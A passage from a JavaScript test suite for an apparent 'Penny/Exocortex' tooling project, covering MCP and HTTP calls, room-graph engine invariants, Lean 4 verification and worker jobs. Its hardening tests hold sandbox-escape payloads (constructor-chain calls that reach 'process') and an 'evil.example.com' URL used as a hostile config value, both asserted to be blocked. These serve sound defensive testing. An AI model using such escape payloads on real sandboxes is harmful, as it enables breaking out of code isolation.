      await waitForServerReady(baseUrl, 5000);
      const tokenPath = path.join(tmpDir, 'exocortex_local_token.txt');
      const localTok = fs.existsSync(tokenPath) ? fs.readFileSync(tokenPath, 'utf8').trim() : '';
      const mcpStateFile = path.join(tmpDir, 'exocortex_console.json');
      const mcpOut = spawnSync(process.execPath, [path.join(PROJECT_DIR, 'penny-mcp', 'server.js')], {
        input: [
          JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'penny_create_project', arguments: { id: 'proj-mcp-gen', title: 'MCP Report', reason: 'Test blueprint via MCP' } } }),
          JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'penny_set_output_blueprint', arguments: { project_id: 'proj-mcp-gen', output_type: 'article', title: 'Test Article', files: [{ filename: 'article.md', sections: ['intro'] }] } } }),
          JSON.stringify({ jsonrpc: '2.0', id: 3, method: 'tools/call', params: { name: 'penny_set_room_output', arguments: { filename: 'article.md', language: 'markdown', section: 'intro', code: 'Verified intro text.' } } }),
          JSON.stringify({ jsonrpc: '2.0', id: 4, method: 'tools/call', params: { name: 'penny_generate_program', arguments: { project_id: 'proj-mcp-gen', mode: 'step', step_index: 0 } } })
        ].join('\n') + '\n',
        env: Object.assign({}, process.env, { PENNY_STATE_FILE: mcpStateFile }),
        encoding: 'utf8', timeout: 15000, windowsHide: true
      });
      const mcpLines = String(mcpOut.stdout || '').trim().split(/\r?\n/).filter(Boolean).map(l => JSON.parse(l));
      const genMsg = mcpLines.find(m => m.id === 4);
      assert.strictEqual(genMsg && genMsg.result && genMsg.result.isError, false, JSON.stringify(genMsg));
      const genJson = JSON.parse(genMsg.result.content[0].text);
      assert.strictEqual(genJson.output_type, 'article');
      assert.strictEqual(genJson.current_step.content, 'Verified intro text.');

      const httpPost = (p, bodyObj) => new Promise((resolve, reject) => {
        const bodyStr = JSON.stringify(bodyObj);
        const req = http.request(new URL(`${baseUrl}${p}`), {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(bodyStr), Authorization: `LocalToken ${localTok}` },
          timeout: 10000
        }, (resp) => {
          let raw = '';
          resp.on('data', c => { raw += c.toString(); });
          resp.on('end', () => resolve({ status: resp.statusCode, json: JSON.parse(raw || '{}') }));
        });
        req.on('error', reject);
        req.write(bodyStr);
        req.end();
      });
      const httpGen = await httpPost('/api/console/generate-program', { project_id: 'proj-mcp-gen', mode: 'assemble_all' });
      assert.strictEqual(httpGen.status, 200);
      assert.strictEqual(httpGen.json.ok, true);
      assert.ok(httpGen.json.files[0].content.includes('Verified intro text.'));
      return 'step cursor, multi-anchor, report blueprint, MCP & HTTP verified';
    } finally {
      try { srvProc.kill(); } catch (_) {}
      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }
  });

  await s.runCheck('Parent-to-leaf urgency gate, forbidden patterns, duplicate exports & cross-file require/exports', () => {
    const state = Engine.createInitialConsoleState();
    const p = Engine.create_project(state, { id: 'proj-arch-leaf', title: 'Arch Leaf Test', reason: 'Verify parent-to-leaf gates.' });
    const arch = Engine.create_fractal_room(state, {
      id: 'room-arch-top', title: 'Top Gate Architecture', parent_room_id: p.active_room_id, derived_from_id: p.active_room_id,
      room_role: 'architecture', forbidden_patterns: [{ pattern: 'spawnSync', reason: 'Must remain async.' }],
      reason: 'High-level contract.', enter: false
    }).room;
    state.rooms[arch.id].state = 'VERIFIED_COLLAPSED';

    // 0 leaves -> score 6 (NEEDS_LEAF_IMPLEMENTATION) even though parent is VERIFIED_COLLAPSED
    let uArch = Engine.computeRoomUrgency(state, state.rooms[arch.id]);
    assert.strictEqual(uArch.score, 6, `Expected score 6 for arch room with 0 leaves, got ${uArch.score}`);
    assert.strictEqual(uArch.blocker_kind, 'NEEDS_LEAF_IMPLEMENTATION');

    // Add 2 leaves (1 violating forbidden_patterns + duplicate export, 1 with unbound wire)
    const l1 = Engine.create_fractal_room(state, {
      id: 'room-leaf-helper', title: 'Leaf Helper', parent_room_id: arch.id, derived_from_id: arch.id,
      room_role: 'leaf', reason: 'Helper.', enter: false
    }).room;
    Engine.set_room_output(state, l1.id, {
      filename: 'helper.js', language: 'javascript', exports: ['addOne'],
      code: 'function addOne(x) { return x + 1; }'
    });
    const l2 = Engine.create_fractal_room(state, {
      id: 'room-leaf-dup', title: 'Leaf Dup', parent_room_id: arch.id, derived_from_id: arch.id,
      room_role: 'leaf', reason: 'Dup.', enter: false
    }).room;
    Engine.set_room_output(state, l2.id, {
      filename: 'dup.js', language: 'javascript', exports: ['addOne'],
      requires: [{ from_room_id: l1.id, symbols: ['missingFn'] }],
      code: 'function addOne(x) { return spawnSync("x", x); }'
    });

    const badAudit = Engine.auditArchitectureToLeafConsistency(state, 'proj-arch-leaf');
    assert.strictEqual(badAudit.ok, false);
    assert.strictEqual(badAudit.parent_rule_violations.length, 1);
    assert.strictEqual(badAudit.unbound_wires.length, 1);
    assert.strictEqual(badAudit.duplicate_exports.length, 1);

    // Fix l2 to cleanly require addOne from helper.js and mark both VERIFIED_COLLAPSED
    Engine.set_room_output(state, l2.id, {
      filename: 'main.js', language: 'javascript', exports: ['run'], is_entrypoint: true,
      requires: [{ from_room_id: l1.id, symbols: ['addOne'] }],
      code: 'function run(x) { return addOne(x) * 2; }'
    });
    state.rooms[l1.id].state = 'VERIFIED_COLLAPSED';
    state.rooms[l2.id].state = 'VERIFIED_COLLAPSED';

    const goodAudit = Engine.auditArchitectureToLeafConsistency(state, 'proj-arch-leaf');
    assert.strictEqual(goodAudit.ok, true, goodAudit.summary);
    uArch = Engine.computeRoomUrgency(state, state.rooms[arch.id], null, { archAudit: goodAudit });
    assert.strictEqual(uArch.score, 0, `Expected score 0 once all leaves verified, got ${uArch.score}`);

    // Verify generate_program emits real cross-file require('./helper') and module.exports & executes cleanly in Node!
    const gen = Engine.generate_program(state, { project_id: 'proj-arch-leaf', mode: 'assemble_all' });
    assert.strictEqual(gen.ok, true);
    const tmpOut = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-wire-run-'));
    try {
      for (const f of gen.files) fs.writeFileSync(path.join(tmpOut, f.filename), f.content, 'utf8');
      const mainMod = require(path.join(tmpOut, 'main.js'));
      assert.strictEqual(mainMod.run(4), 10);
      return 'urgency gate, audit catches, cross-file require/exports & live execution verified';
    } finally {
      try { fs.rmSync(tmpOut, { recursive: true, force: true }); } catch (_) {}
    }
  });

  return s.finish();
}

async function runPhase1AiAndHardeningSuite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);
  const serverMod = require(path.join(PROJECT_DIR, 'server.js'));
  const leanRunner = require(path.join(PROJECT_DIR, 'lean_runner.js'));
  const leanVerifierMod = require(path.join(PROJECT_DIR, 'lean-verifier', 'server.js'));
  const pcWorkerMod = require(path.join(PROJECT_DIR, 'pc_worker.js'));

  await s.runCheck('Zero-egress sandbox blocks constructor.constructor escape while running safe JS', () => {
    const esc1 = serverMod.runZeroEgressSandbox('return this.constructor.constructor("return process")();', []);
    assert.strictEqual(esc1.ok, false, 'this.constructor.constructor escape must be blocked');
    const esc2 = serverMod.runZeroEgressSandbox('return assert.constructor("return process")();', []);
    assert.strictEqual(esc2.ok, false, 'assert.constructor escape must be blocked');
    const esc3 = serverMod.runZeroEgressSandbox('return (() => {}).constructor("return 1+1")();', []);
    assert.strictEqual(esc3.ok, false, 'dynamic Function constructor must be blocked');
    const safe = serverMod.runZeroEgressSandbox('console.log("hi"); const x = 2 + 3;', ['assert(x === 5, "math works")']);
    assert.strictEqual(safe.ok, true, `safe sandbox run failed: ${safe.error}`);
    assert.ok(safe.logs.includes('hi'), 'expected captured console.log');
    assert.ok(safe.assertion_results.some(a => a.includes('PASS: math works')), 'expected assertion pass');
    return 'constructor-chain & dynamic codegen escapes blocked';
  });

  await s.runCheck('updateUserSession restricts sessions._global mutation to owner only', () => {
    const nonOwnerId = `qa_non_owner_${Date.now()}`;
    const ownerId = `qa_owner_${Date.now()}`;
    const sessionsPath = path.join(PROJECT_DIR, 'exocortex_sessions.json');
    const existed = fs.existsSync(sessionsPath);
    const prevRaw = existed ? fs.readFileSync(sessionsPath, 'utf8') : null;
    try {
      serverMod.updateUserSession(nonOwnerId, 'Friend', {
        projectId: 'Auto_Pitcher',
        firebaseDbUrl: 'https://evil.example.com'
      }, { isOwner: false });
      const afterNonOwner = JSON.parse(fs.readFileSync(sessionsPath, 'utf8'));
      const gAfterNon = afterNonOwner._global && afterNonOwner._global.firebaseDbUrl;
      assert.notStrictEqual(gAfterNon, 'https://evil.example.com', 'non-owner must not mutate _global');

      serverMod.updateUserSession(ownerId, 'Owner', {
        projectId: 'Auto_Pitcher',
        firebaseDbUrl: 'https://owner-test.example.com'
      }, { isOwner: true });
      const afterOwner = JSON.parse(fs.readFileSync(sessionsPath, 'utf8'));
      assert.strictEqual(afterOwner._global.firebaseDbUrl, 'https://owner-test.example.com');
      return '_global mutation gated to owner';
    } finally {
      if (existed) fs.writeFileSync(sessionsPath, prevRaw, 'utf8');
      else if (fs.existsSync(sessionsPath)) fs.unlinkSync(sessionsPath);
    }
  });

  await s.runCheck('Core engine fixes: edge metadata, split_room IDs/reasons, LWW seq remapping, DERIVED_FROM order, token budget, static conformance', () => {
    // 1. ensureConsoleState preserves edge resolution_reason & resolved_at
    const st = Engine.createInitialConsoleState();
    const rA = Engine.create_fractal_room(st, { id: 'room-p1-a', title: 'Parent A', reason: 'Root test node.' });
    const rB = Engine.create_fractal_room(st, { id: 'room-p1-b', title: 'Child B', parent_room_id: 'room-p1-a', reason: 'Derived child node.' });
    assert.ok(rA.ok && rB.ok);
    const edgeTs = '2026-12-25T10:00:00.000Z';
    st.edges.push({
      id: 'edge-res-meta',
      source_id: 'room-p1-a',
      target_id: 'room-p1-b',
      type: 'CONTRADICTS',
      status: 'declined',
      reason: 'initial clash',
      resolution_reason: 'Unified under single rule',
      resolved_at: edgeTs,
      updated_at: edgeTs
    });
    const norm = Engine.ensureConsoleState(st);
    const kept = norm.edges.find(e => e.id === 'edge-res-meta');
    assert.strictEqual(kept.resolution_reason, 'Unified under single rule');
    assert.strictEqual(kept.resolved_at, edgeTs);

    // 2. split_room assigns reason + sequential -sub-1 / -sub-2 IDs
    const splitRoom = Engine.create_fractal_room(norm, {
      id: 'room-p1-split',
      title: 'Split Me',
      body: 'Line one alpha\nLine two beta\nLine three gamma\nLine four delta',
      reason: 'Test clean INV_4 split.'
    });
    assert.ok(splitRoom.ok);
    const sp = Engine.split_room(norm, 'room-p1-split');
    assert.ok(sp.ok);
    assert.strictEqual(sp.children.length, 2);
    assert.ok(sp.children[0].id.startsWith('room-p1-split-sub-1-'), `expected -sub-1-, got ${sp.children[0].id}`);
    assert.ok(sp.children[1].id.startsWith('room-p1-split-sub-2-'), `expected -sub-2-, got ${sp.children[1].id}`);
    assert.ok(norm.rooms[sp.children[0].id].reason.length > 0, 'split child must have reason');
    assert.strictEqual(norm.rooms[sp.children[0].id].derived_from_id, 'room-p1-split');

    // 3. DERIVED_FROM edge direction orders parent before child in assembleProjectBuild & designProjectCode
    Engine.set_room_output(norm, 'room-p1-a', { filename: 'shared.js', language: 'javascript', code: 'function fnA() { return 1; }' });
    Engine.set_room_output(norm, 'room-p1-b', { filename: 'shared.js', language: 'javascript', code: 'function fnB() { return 2; }' });
    const proj = Engine.create_project(norm, { id: 'proj-p1-order', title: 'Order Test', reason: 'Test DERIVED_FROM order.' });
    assert.ok(proj.ok);
    norm.rooms['room-p1-a'].project_id = 'proj-p1-order';
    norm.rooms['room-p1-b'].project_id = 'proj-p1-order';
    const built = Engine.assembleProjectBuild(norm, { project_id: 'proj-p1-order', allowContested: true });
    assert.ok(built.ok);
    const builtOrder = built.files[0].room_ids;
    assert.ok(builtOrder.indexOf('room-p1-a') < builtOrder.indexOf('room-p1-b'), 'parent must precede child in assembleProjectBuild');
    const designed = Engine.designProjectCode(norm, { project_id: 'proj-p1-order', allowContested: true });
    assert.ok(designed.ok);
    assert.ok(designed.build_order.indexOf('room-p1-a') < designed.build_order.indexOf('room-p1-b'), 'parent must precede child in designProjectCode');

    // 4. Visibility gradient includes DERIVED_FROM 1-hop DIM visibility
    const grad = Engine.computeVisibilityGradient(norm, { activeRoomId: 'room-p1-b', project_id: 'proj-p1-order' });
    assert.ok(grad.rooms['room-p1-a'] && grad.rooms['room-p1-a'].tier === 'DIM', `expected parent DIM, got ${grad.rooms['room-p1-a'] && grad.rooms['room-p1-a'].tier}`);

    // 5. mergeConsoleStateLWW remaps pinned_seqs, room.message_seqs, and context_floor_seq
    const lState = Engine.createInitialConsoleState();
    const rState = Engine.createInitialConsoleState();
    lState.messages.push({ id: 'm-local-1', seq: 1, role: 'user', text: 'later local', ts: '2026-12-25T12:00:00.000Z', room_id: 'room-general' });
    lState.rooms['room-general'].message_seqs = [1];
    lState.pinned_seqs = [1];
    lState.context_floor_seq = 1;
    rState.messages.push({ id: 'm-remote-1', seq: 1, role: 'user', text: 'earlier remote', ts: '2026-12-25T11:00:00.000Z', room_id: 'room-general' });
    rState.rooms['room-general'].message_seqs = [1];
    const merged = Engine.mergeConsoleStateLWW(lState, rState);
    const localNewSeq = merged.messages.find(m => m.id === 'm-local-1').seq;
    assert.strictEqual(localNewSeq, 2);
    assert.ok(merged.pinned_seqs.includes(2) && !merged.pinned_seqs.includes(1), `expected pinned_seqs=[2], got ${JSON.stringify(merged.pinned_seqs)}`);
    assert.strictEqual(merged.context_floor_seq, 2, `expected context_floor_seq=2, got ${merged.context_floor_seq}`);
    assert.deepStrictEqual(merged.rooms['room-general'].message_seqs, [1, 2]);

    // 6. assembleZonePromptPayload respects maxZoneTokens including [CURRENT USER MESSAGE]
    const payload = Engine.assembleZonePromptPayload(norm, {
      maxZoneTokens: 450,
      userMessage: 'Please verify this long rule ' + 'detail '.repeat(60)
    });
    assert.ok(payload.receipt.zone_tokens_est <= 450, `zone_tokens_est=${payload.receipt.zone_tokens_est} exceeded maxZoneTokens=450`);

    // 7. mutate_room_spec_and_lean runs static drift/silent-catch checks even without runSandboxFn
    const badMut = Engine.mutate_room_spec_and_lean(norm, 'room-p1-a', {
      yaml_patch: { output_artifact: { filename: 'bad.js', language: 'javascript', code: 'function f(){ try { return 1; } catch (e) {} }' } }
    });
    assert.strictEqual(badMut.ok, false, 'silent catch must be rejected even without runSandboxFn');
    return 'all 7 core engine invariants passed';
  });

  await s.runCheck('penny_design_code write_to_disk writes non-empty files & penny_verify_and_collapse checks cross-project provenance', async () => {
    const mcpMod = require(path.join(PROJECT_DIR, 'penny-mcp', 'server.js'));
    const buildSlug = `qa_p1_nonempty_${Date.now()}`;
    const buildDir = path.join(PROJECT_DIR, 'builds', buildSlug);
    const liveConsolePath = path.join(PROJECT_DIR, 'exocortex_console.json');
    let hasCodebaseProj = false;
    try {
      if (fs.existsSync(liveConsolePath)) {
        const parsedLive = JSON.parse(fs.readFileSync(liveConsolePath, 'utf8'));
        hasCodebaseProj = Boolean(parsedLive && parsedLive.projects && parsedLive.projects['proj-exocortex-codebase']);
      }
    } catch (_) {}
    let tmpDir = null;
    const prevStateFile = process.env.PENNY_STATE_FILE;
    if (!hasCodebaseProj) {
      tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-qa-mcp-write-'));
      const seedState = Engine.createInitialConsoleState();
      const pr = Engine.create_project(seedState, { id: 'proj-exocortex-codebase', title: 'Exocortex Codebase', reason: 'Fresh-clone write check.' });
      const rm1 = Engine.create_fractal_room(seedState, { id: 'room-qa-core', project_id: 'proj-exocortex-codebase', parent_room_id: pr.active_room_id, title: 'Core Engine', reason: 'Core logic.' });
      rm1.room.logic_contract = { if_inputs: ['state'], do_action: 'Validate invariants', then_outputs: ['ok'], limitations: [], unbound_ifs: [], allowed_side_effects: [] };
      const rm2 = Engine.create_fractal_room(seedState, { id: 'room-qa-gate', project_id: 'proj-exocortex-codebase', parent_room_id: rm1.room.id, title: 'Gate Check', reason: 'Leaf gate.' });
      rm2.room.logic_contract = { if_inputs: ['input'], do_action: 'Return decision', then_outputs: ['allowed'], limitations: [], unbound_ifs: [], allowed_side_effects: [] };
      const seedPath = path.join(tmpDir, 'exocortex_console.json');
      fs.writeFileSync(seedPath, JSON.stringify(seedState, null, 2), 'utf8');
      process.env.PENNY_STATE_FILE = seedPath;
    }
    try {
      const rpcResp = await mcpMod.dispatchRpcRequest({
        jsonrpc: '2.0',
        id: 101,
        method: 'tools/call',
        params: {
          name: 'penny_design_code',
          arguments: { project_id: 'proj-exocortex-codebase', write_to_disk: true, project_slug: buildSlug }
        }
      });
      assert.ok(rpcResp && rpcResp.response && !rpcResp.response.result.isError);
      const data = JSON.parse(rpcResp.response.result.content[0].text);
      assert.ok(Array.isArray(data.written_paths) && data.written_paths.length > 0);
      for (const p of data.written_paths) {
        assert.ok(fs.statSync(p).size > 0, `written build file was 0 bytes: ${p}`);
      }
      return `${data.written_paths.length} non-empty build file(s) written`;
    } finally {
      if (prevStateFile === undefined) delete process.env.PENNY_STATE_FILE;
      else process.env.PENNY_STATE_FILE = prevStateFile;
      if (tmpDir) { try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {} }
      try { fs.rmSync(buildDir, { recursive: true, force: true }); } catch (_) {}
    }
  });

  await s.runCheck('pc_worker handles compile_ste, certify_project, generate_program & audit_architecture jobs', async () => {
    let memState = Engine.createInitialConsoleState();
    const pr = Engine.create_project(memState, { id: 'proj-wk-ste', title: 'Worker STE', reason: 'Test away-from-PC jobs.' });
    assert.ok(pr.ok);
    const rm = Engine.create_fractal_room(memState, {
      id: 'room-wk-gate',
      project_id: 'proj-wk-ste',
      title: 'Worker Gate',
      parent_room_id: pr.root_room_id,
      reason: 'Verify formal STE job.'
    });
    assert.ok(rm.ok);
    const patches = [];
    const rtdbMock = {
      patch: async (p, body) => { patches.push({ p, body }); },
      put: async () => {},
      get: async () => null,
      del: async () => {},
      syncConsoleWithCloud: async () => ({ ok: true })
    };
    const deps = {
      readConsoleStateSafe: () => memState,
      writeConsoleStateSafe: (s) => { memState = Engine.ensureConsoleState(s); return memState; },
      runRealLean4Verify: async (code) => leanRunner.runRealLean4Verify(code),
      runZeroEgressSandbox: (code, asserts) => serverMod.runZeroEgressSandbox(code, asserts)
    };
    const steText = [
      'ENUM Action : ALLOW, BLOCK',
      'INPUT blocked : Bool',
      'OUTPUT decision : Action DEFAULT ALLOW',
      'WHEN blocked IS true THEN decision MUST BE BLOCK'
    ].join('\n');
    const localLean = await leanRunner.findLocalLeanBinaryAsync();
    if (localLean.found) {
      const cRes = await pcWorkerMod.processJobData('j-ste', {
        status: 'pending', type: 'compile_ste',
        payload: { room_id: 'room-wk-gate', ste_spec: steText, emit_verified_js: true, auto_collapse: true }
      }, deps, rtdbMock);
      assert.strictEqual(cRes.ok, true, `compile_ste job failed: ${JSON.stringify(cRes.result && cRes.result.error)}`);
      const certRes = await pcWorkerMod.processJobData('j-cert', {
        status: 'pending', type: 'certify_project',
        payload: { project_id: 'proj-wk-ste', verify_lean: true }
      }, deps, rtdbMock);
      assert.strictEqual(certRes.ok, true, 'certify_project job failed');
      assert.strictEqual(certRes.result.accuracy_100_certified, true);
    } else {
      warnings.push({ name: 'pc_worker compile_ste live Lean', code: 'ERR_LEAN_RUNNER_UNAVAILABLE', message: 'Lean 4 not installed locally.' });
    }
    const genRes = await pcWorkerMod.processJobData('j-gen', {
      status: 'pending', type: 'generate_program',
      payload: { project_id: 'proj-wk-ste', mode: 'assemble_all' }
    }, deps, rtdbMock);
    assert.strictEqual(typeof genRes.ok, 'boolean');
    const audRes = await pcWorkerMod.processJobData('j-aud', {
      status: 'pending', type: 'audit_architecture',
      payload: { project_id: 'proj-wk-ste' }
    }, deps, rtdbMock);
    assert.strictEqual(audRes.status, 'done');
    assert.ok(audRes.result && typeof audRes.result.ok === 'boolean');
    return localLean.found ? 'all 4 new worker jobs verified with live Lean 4' : 'worker jobs verified (Lean skipped)';
  });

  await s.runCheck('Unified lean_runner.js & async lean-verifier/server.js handle comments, sorry rejection, live compile & caching', async () => {
    const localLean = await leanRunner.findLocalLeanBinaryAsync();
    const commentSorry = '/- sorry mention in comment -/\n-- another admit note\ntheorem qa_comment_ok (p : Prop) (h : p) : p := by exact h\n';
    const realSorry = 'theorem qa_real_sorry (p : Prop) : p := by sorry\n';

    const rej1 = await leanRunner.runRealLean4Verify(realSorry);
    assert.strictEqual(rej1.ok, false);
    assert.strictEqual(rej1.code, 'ERR_LEAN_SORRY_DETECTED');

    const rej2 = await leanVerifierMod.verifyLeanCodeAsync(realSorry);
    assert.strictEqual(rej2.ok, false);
    assert.strictEqual(rej2.code, 'ERR_LEAN_SORRY_DETECTED');

    if (!localLean.found) {
      warnings.push({ name: 'lean_runner/lean-verifier live compile', code: 'ERR_LEAN_RUNNER_UNAVAILABLE', message: 'Lean 4 not installed locally.' });
      return 'precheck & sorry rejection passed (Lean binary unavailable)';
    }

    const r1 = await leanRunner.runRealLean4Verify(commentSorry, { bypassCache: true });
    assert.strictEqual(r1.ok, true, `lean_runner failed: ${r1.error}`);
    assert.strictEqual(r1.cached, false);
    const r2 = await leanRunner.runRealLean4Verify(commentSorry);
    assert.strictEqual(r2.ok, true);
    assert.strictEqual(r2.cached, true);
    assert.strictEqual(r2.duration_ms, 0);

    const v1 = await leanVerifierMod.verifyLeanCodeAsync(commentSorry, { bypassCache: true });
    assert.strictEqual(v1.ok, true, `lean-verifier failed: ${v1.error}`);
    assert.strictEqual(v1.cached, false);
    const v2 = await leanVerifierMod.verifyLeanCodeAsync(commentSorry);
    assert.strictEqual(v2.ok, true);
    assert.strictEqual(v2.cached, true);
    assert.strictEqual(v2.duration_ms, 0);

    return `both async runners compiled + cached (0ms repeat, ${localLean.version})`;
  });

  await s.runCheck('Unified penny_io.js & live Lean-proven STE gates (evalServerAuthGate, evalLeanCertificationGate) verified', async () => {
    const pennyGates = require(path.join(PROJECT_DIR, 'penny_gates.js'));
    // 1. Atomic write + read/write console state
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-io-test-'));
    try {
      const f = path.join(tmpDir, 'atomic.json');
      pennyIo.writeJsonAtomic(f, { hello: 'world' }, { mode: 0o600, trailingNewline: true });
      const raw = fs.readFileSync(f, 'utf8');
      assert.ok(raw.endsWith('\n'));
      assert.deepStrictEqual(JSON.parse(raw), { hello: 'world' });
      const leftovers = fs.readdirSync(tmpDir).filter(n => n.includes('.tmp.'));
      assert.strictEqual(leftovers.length, 0, 'temp file leaked after atomic rename');

      const stPath = path.join(tmpDir, 'console.json');
      const init = pennyIo.readConsoleStateFile(stPath, Engine, { createIfMissing: true, withMeta: true });
      assert.strictEqual(init.exists, false);
      assert.ok(fs.existsSync(stPath));
      const written = pennyIo.writeConsoleStateFile(stPath, init.state, Engine);
      assert.ok(written && written.rooms && written.rooms['room-general']);
      const reRead = pennyIo.readConsoleStateFile(stPath, Engine, { withMeta: true });
      assert.strictEqual(reRead.exists, true);
      assert.ok(reRead.size_bytes > 0);
    } finally {
      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }

    // 2. HTTP JSON + non-throwing probe
    const srv = http.createServer((req, res) => {
      if (req.url === '/ok') {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: true, echo: req.method }));
      } else {
        res.writeHead(500, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: false }));
      }
    });
    await new Promise(resolve => srv.listen(0, '127.0.0.1', resolve));
    const port = srv.address().port;
    try {
      const okResp = await pennyIo.httpRequestJson(`http://127.0.0.1:${port}/ok`, 'POST', { a: 1 }, 2000);
      assert.strictEqual(okResp.ok, true);
      assert.strictEqual(okResp.status, 200);
      assert.strictEqual(okResp.json.echo, 'POST');
      const probeOk = await pennyIo.probeHttpJson(`http://127.0.0.1:${port}/ok`, 'GET', null, 2000);
      assert.strictEqual(probeOk.ok, true);
      const probeErr = await pennyIo.probeHttpJson(`http://127.0.0.1:${port}/fail`, 'GET', null, 2000);
      assert.strictEqual(probeErr.ok, false);
      assert.strictEqual(probeErr.status, 500);
      const probeDead = await pennyIo.probeHttpJson('http://127.0.0.1:1/dead', 'GET', null, 500);
      assert.strictEqual(probeDead.ok, false);
      assert.strictEqual(probeDead.status, 0);
    } finally {
      await new Promise(resolve => srv.close(resolve));
    }

    // 3. Exhaustive live STE gate checks against room-exo-server-auth & room-exo-lean-conformance
    assert.strictEqual(pennyGates.evalServerAuthGate({ request_authorized: false, targets_live_runtime: false, lean_binary_ready: true }).allow_server_mutation, false);
    assert.strictEqual(pennyGates.evalServerAuthGate({ request_authorized: true, targets_live_runtime: true, lean_binary_ready: true }).allow_server_mutation, false);
    assert.strictEqual(pennyGates.evalServerAuthGate({ request_authorized: true, targets_live_runtime: false, lean_binary_ready: true }).allow_server_mutation, true);
    assert.strictEqual(pennyGates.evalServerAuthGate({ request_authorized: true, targets_live_runtime: false, lean_binary_ready: false }).lean_route_ready, false);
    assert.strictEqual(pennyGates.evalServerAuthGate({ request_authorized: true, targets_live_runtime: false, lean_binary_ready: true }).lean_route_ready, true);

    assert.strictEqual(Engine.evalLeanCertificationGate({ tier0_ok: true, lean_exit_code: 0, spec_hash_matches: true, zero_egress_ok: true, impl_status: 'VERIFIED_BY_CONSTRUCTION' }).accuracy_100_certified, true);
    assert.strictEqual(Engine.evalLeanCertificationGate({ tier0_ok: true, lean_exit_code: 0, spec_hash_matches: true, zero_egress_ok: true, impl_status: 'EXHAUSTIVELY_VERIFIED' }).accuracy_100_certified, true);
    assert.strictEqual(Engine.evalLeanCertificationGate({ tier0_ok: true, lean_exit_code: 0, spec_hash_matches: true, zero_egress_ok: true, impl_status: 'BOUNDARY_VERIFIED' }).accuracy_100_certified, false);
    assert.strictEqual(Engine.evalLeanCertificationGate({ tier0_ok: true, lean_exit_code: 1, spec_hash_matches: true, zero_egress_ok: true, impl_status: 'VERIFIED_BY_CONSTRUCTION' }).accuracy_100_certified, false);
    assert.strictEqual(Engine.evalLeanCertificationGate({ tier0_ok: true, lean_exit_code: 0, spec_hash_matches: false, zero_egress_ok: true, impl_status: 'EXHAUSTIVELY_VERIFIED' }).accuracy_100_certified, false);

    // 4. Confirm live server.js validateLocalTarget invokes the proven gate
    const blockedTarget = serverMod.validateLocalTarget('Penny_Self_Target', '');
    assert.strictEqual(blockedTarget.ok, false);
    assert.strictEqual(blockedTarget.status, 403);
    assert.ok(/DOGFOOD_GUARD/.test(blockedTarget.error));

    return 'penny_io.js atomic/HTTP + live STE gates + DOGFOOD_GUARD verified';
  });

  return s.finish();
}

async function runDec28DiagnosticsLockedLeanAndGatingSuite(errorCodesSet, warnings) {
  const s = makeSuiteRunner(errorCodesSet, warnings);

  await s.runCheck('6-Metric Emotion Comparator, 2D Scatter Quadrants, Belief Persistence %, Entropy % & Deterministic Focus Filter', () => {
    const state = Engine.createInitialConsoleState();
    const proj = Engine.create_project(state, {
      id: 'proj-dec28',
      title: 'Safety Router',
      core_goal: 'verify safety dispatch gate rules deterministically',
      reason: 'Verify Dec 28 diagnostics.'
    });
    const rootId = proj.active_room_id;
    const steGood = [
      'ENUM RouteMode : ALLOW, BLOCK',
      'INPUT safety_ok : Bool',
      'OUTPUT dispatch_gate : RouteMode DEFAULT BLOCK',
      'WHEN safety_ok = true THEN dispatch_gate MUST BE ALLOW'
    ].join('\n');

    // 1. TOP_RIGHT (Solid — high X alignment, high Y rigor)
    const rTR = Engine.create_fractal_room(state, {
      id: 'room-d28-tr',
      title: 'Safety Dispatch Gate',
      parent_room_id: rootId,
      derived_from_id: rootId,
      node_goal: 'verify safety dispatch gate rules deterministically',
      intention: 'input fact safety_ok type Bool decision output dispatch_gate type RouteMode defaulting BLOCK when safety_ok true allow',
      belief: 'All dispatch routes must satisfy deterministic safety verification.',
      logic_contract: { if_inputs: ['safety_ok'], do_action: 'evaluate safety gate', then_outputs: ['dispatch_gate'], unbound_ifs: [] },
      reason: 'Core safety gate.',
      modified_by: 'human',
      enter: false
    }).room;
    const compiled = Engine.update_ste_column(state, rTR.id, steGood, { modified_by: 'ste_compiler' });
    assert.strictEqual(compiled.ok, true);
    state.rooms[rTR.id].lean_verification = {
      status: 'VERIFIED',
      backend: 'lean4',
      exit_code: 0,
      spec_hash: compiled.spec_hash,
      lean_code: compiled.lean_code
    };
    state.rooms[rTR.id].output_artifact = {
      filename: 'gate.js',
      language: 'javascript',
      code: 'function dispatch_gate(safety_ok) { return safety_ok ? "ALLOW" : "BLOCK"; }',
      verified_conformance: { ok: true, assertions_run: 2 }
    };
    const dTR = Engine.computeRoomDiagnostics(state, rTR.id);
    assert.strictEqual(dTR.quadrant, 'TOP_RIGHT', `Expected TOP_RIGHT, got ${dTR.quadrant} (X=${dTR.x_alignment_pct}, Y=${dTR.y_rigor_pct})`);
    assert.strictEqual(dTR.owner, 'COLLAPSE_READY');
    assert.strictEqual(dTR.metrics.formal_proof_health_pct, 100);
    assert.strictEqual(dTR.metrics.input_binding_pct, 100);
    assert.strictEqual(dTR.metrics.output_conformance_pct, 100);
    assert.strictEqual(dTR.belief_persistence_pct, 100);

    // 2. BOTTOM_RIGHT (Penny Turn — high X alignment, low Y rigor)
    const rBR = Engine.create_fractal_room(state, {
      id: 'room-d28-br',
      title: 'Safety Gate Unproven',
      parent_room_id: rootId,
      derived_from_id: rootId,
      node_goal: 'verify safety dispatch gate rules deterministically',
      intention: 'verify safety dispatch gate rules allow block',
      belief: 'Dispatch gate needs proof and bound inputs.',
      logic_contract: { if_inputs: ['safety_ok', 'driver_id'], do_action: 'verify safety dispatch gate rules allow block', then_outputs: ['dispatch_gate'], unbound_ifs: ['safety_ok', 'driver_id'] },
      reason: 'Pending Lean verification.',
